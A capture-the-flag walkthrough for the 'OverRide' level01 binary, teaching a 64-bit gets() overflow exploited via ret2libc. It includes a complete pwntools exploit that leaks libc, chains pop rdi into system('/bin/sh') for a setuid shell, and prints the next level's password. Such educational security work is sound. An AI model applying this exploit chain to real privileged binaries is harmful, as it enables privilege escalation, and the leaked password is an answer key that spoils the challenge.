# OverRide - level01 (turner) Walkthrough

> 64-bit stack buffer overflow → ret2libc to spawn `/bin/sh`
> **Result (level02 password): `5suzslrbf5mytat7ypad75nqn3ebb9t2`**

This write-up explains the *why* behind each step so that someone new to binary exploitation can follow along.

---

## 0. Goal

`turner` is a **setuid binary**, meaning it runs with the privileges of its owner (`flag01`).
If we exploit a vulnerability in it to **spawn a shell (`/bin/sh`)**, that shell runs as `flag01`
and can read `/home/flag01/.pass` (= the next level's password), which only `flag01` can read.

```
$ cat /home/flag01/.pass
5suzslrbf5mytat7ypad75nqn3ebb9t2
```

---

## 1. Recon

### 1-1. File type

```bash
$ file ./turner
./turner: setuid ELF 64-bit LSB pie executable, x86-64, ... stripped
```

- **64-bit** → calling convention differs from 32-bit (matters later)
- **PIE** → the binary's load address is randomized every run
- **setuid** → a successful exploit gives us the owner's privileges
- **stripped** → no symbols (function names are hidden)

### 1-2. Protections

```bash
$ checksec ./turner
    Stack:      No canary found     # no canary → the overflow goes straight through
    NX:         NX enabled          # stack not executable → no shellcode; reuse code (ROP)
    PIE:        PIE enabled         # binary ASLR
    SHSTK/IBT:  Enabled             # Intel CET markings (NOT enforced on this host → ignore)
```

> **Note:** Even if `SHSTK` (Shadow Stack) shows "Enabled", it has no effect unless the
> kernel/CPU actually enforce it. Check with `grep user_shstk /proc/cpuinfo` (empty = not
> enforced). Here it is not enforced, so classic return-address ROP works.

### 1-3. Source essentials (turner.c)

```c
static void info_leak(void) {
    printf("[TURNER] brief@binary: %p\n", (void *)default_brief);  // leaks a binary address
    printf("[TURNER] libc_start:  %p\n", (void *)exit);            // leaks a libc address
}

static void acquire_target(void) {
    char profile[96];       // 96-byte stack buffer
    info_leak();
    gets(profile);          // ★ unbounded read → stack buffer overflow
    ...
}
```

Two things matter:

1. **`gets(profile)`** — `gets` reads until a newline with no length limit. Feed it more than
   96 bytes and the stack overflows, letting us **overwrite the saved return address.**
2. **`info_leak()`** — it kindly prints the runtime address of `exit`. This is the key to
   defeating ASLR.

---

## 2. Strategy: ret2libc

### Why ret2libc instead of shellcode?

**NX** blocks the classic "put shellcode on the stack and jump to it" trick (the stack is not
executable). So we **reuse code that is already executable (libc)**. libc already contains the
`system` function and the `"/bin/sh"` string, so we just call `system("/bin/sh")`. That is
**ret2libc**.

### How do we beat ASLR?

libc loads at a different address every run, but the **distances between functions inside libc
are fixed**. Since `info_leak` hands us the real address of `exit`:

```
libc_base = (leaked exit address) - (offset of exit within the libc file)
system    = libc_base + (offset of system within libc)
/bin/sh   = libc_base + (offset of the "/bin/sh" string within libc)
```

In pwntools this is a single line:

```python
libc.address = leaked_exit - libc.symbols['exit']
# after this, libc.symbols['system'] and libc.search(b'/bin/sh') return real runtime addresses
```

### What changes because it's 64-bit (important)

The way arguments are passed is different.

- **32-bit:** arguments go on the stack → `[system][ret][arg]`
- **64-bit:** the first argument must be in the **RDI register**

To load a stack value into RDI we need a small snippet of libc code (a **gadget**):

```
pop rdi ; ret      ← pops the top stack value into RDI, then continues
```

Chaining such `ret`-terminated snippets together is called **ROP**.

### Final chain

```
[ padding × OFFSET ]   ← fills up to just before the return address
[ &(pop rdi; ret) ]    ← the ret jumps here
[ &"/bin/sh"      ]    ← pop rdi loads this into RDI
[ &(ret)          ]    ← stack 16-byte alignment (see below)
[ &system         ]    ← runs system("/bin/sh")
```

**The empty alignment `ret`?** 64-bit `system` uses a `movaps` instruction internally that
faults if the stack is not 16-byte aligned. Reaching `system` through a ROP chain can leave the
alignment off by 8, so a single empty `ret` nudges RSP by 8 to fix it. (If it doesn't work, try
0 or 2 of them.)

---

## 3. Finding the offset — the trickiest part of this level

We need "how many padding bytes reach the return address?" **Don't guess — measure.**

### 3-1. Send a cyclic pattern

Feed a pattern where each position is uniquely identifiable, then trigger a crash. 64-bit uses
`n=8`:

```python
p.sendline(cyclic(200, n=8))
```

### 3-2. Crash analysis — RIP vs Fault address

In the core dump:

```
RIP:    0x5b0905f473ab          ← a binary code address (the ret instruction)
Fault:  0x6161616161616172      ← "raaaaaaa" (the pattern!)
```

> **Key lesson:** the return address we wrote (`0x61...72`) is **non-canonical** (not a valid
> 64-bit address), so the CPU faults the instant it tries to jump there. When that happens:
> - `RIP` stays at the **`ret` instruction that attempted the jump** (hence a binary address)
> - the **value it tried to jump to** appears as the **Fault address**
>
> So the offset must be recovered from the **Fault address**, not from `RIP`.

```python
cyclic_find(0x6161616161616172, n=8)   # -> 136
```

→ **OFFSET = 136**

### 3-3. Why 112 was the wrong first guess

Early on, reading the pattern left in RBP at crash time suggested "saved RBP = 104, return =
112", but that value was muddled by the function epilogue. The clean way to confirm:

- put a **marker** at the return address and check whether RIP (or Fault) becomes that value
- `A*120 + deadbeef` → **no crash** = the return address is past offset 120
- `cyclic` + **Fault address** → confirms **136**

---

## 4. Putting the exploit together

```python
from pwn import *
context.binary = './turner'
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')

p = process('./turner')

# 1) exit leak -> libc base
p.recvuntil(b'libc_start: ')
libc.address = int(p.recvline().strip(), 16) - libc.symbols['exit']

# 2) gadgets / symbols
rop     = ROP(libc)
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
ret     = rop.find_gadget(['ret'])[0]
system  = libc.symbols['system']
binsh   = next(libc.search(b'/bin/sh\x00'))

# 3) payload (OFFSET = 136)
payload  = b'A'*136 + p64(pop_rdi) + p64(binsh) + p64(ret) + p64(system)

# 4) fire -> shell
p.recvuntil(b'Target: ')
p.sendline(payload)
p.sendline(b'cat /home/flag01/.pass')
p.interactive()
```

> **Caveat (intermittent failures):** `gets` stops reading at a newline (`0x0a`). If ASLR
> happens to place a `0x0a` byte inside a gadget address, the payload gets truncated and the
> exploit fails. Just **re-run a few times**, or — as the provided `exploit.py` does — skip any
> round whose payload contains `0x0a` and retry automatically for reliability.

---

## 5. Result

```
$ python3 exploit.py
[+] libc base = 0x...
[*] Switching to interactive mode
[TURNER] Target: [TURNER] Target not found.
$ id
uid=1013(flag01) gid=1004(level01) groups=...
$ cat /home/flag01/.pass
5suzslrbf5mytat7ypad75nqn3ebb9t2
```

**level02 password: `5suzslrbf5mytat7ypad75nqn3ebb9t2`**

---

## 6. One-line summary (for review)

```
gets stack overflow
  └─ leak exit to compute libc base (ASLR bypass)
      └─ offset 136 to hijack the return address
          └─ pop rdi to put "/bin/sh" in RDI
              └─ call system("/bin/sh") → flag01 shell
                  └─ read /home/flag01/.pass
```

**Takeaways**
- `gets` must never be used (no length limit)
- NX → ret2libc instead of shellcode
- 64-bit → argument goes in RDI → need a `pop rdi` gadget
- 16-byte stack alignment before calling `system` (`movaps`)
- **Debugging a non-canonical return: recover the offset from the Fault address, not RIP**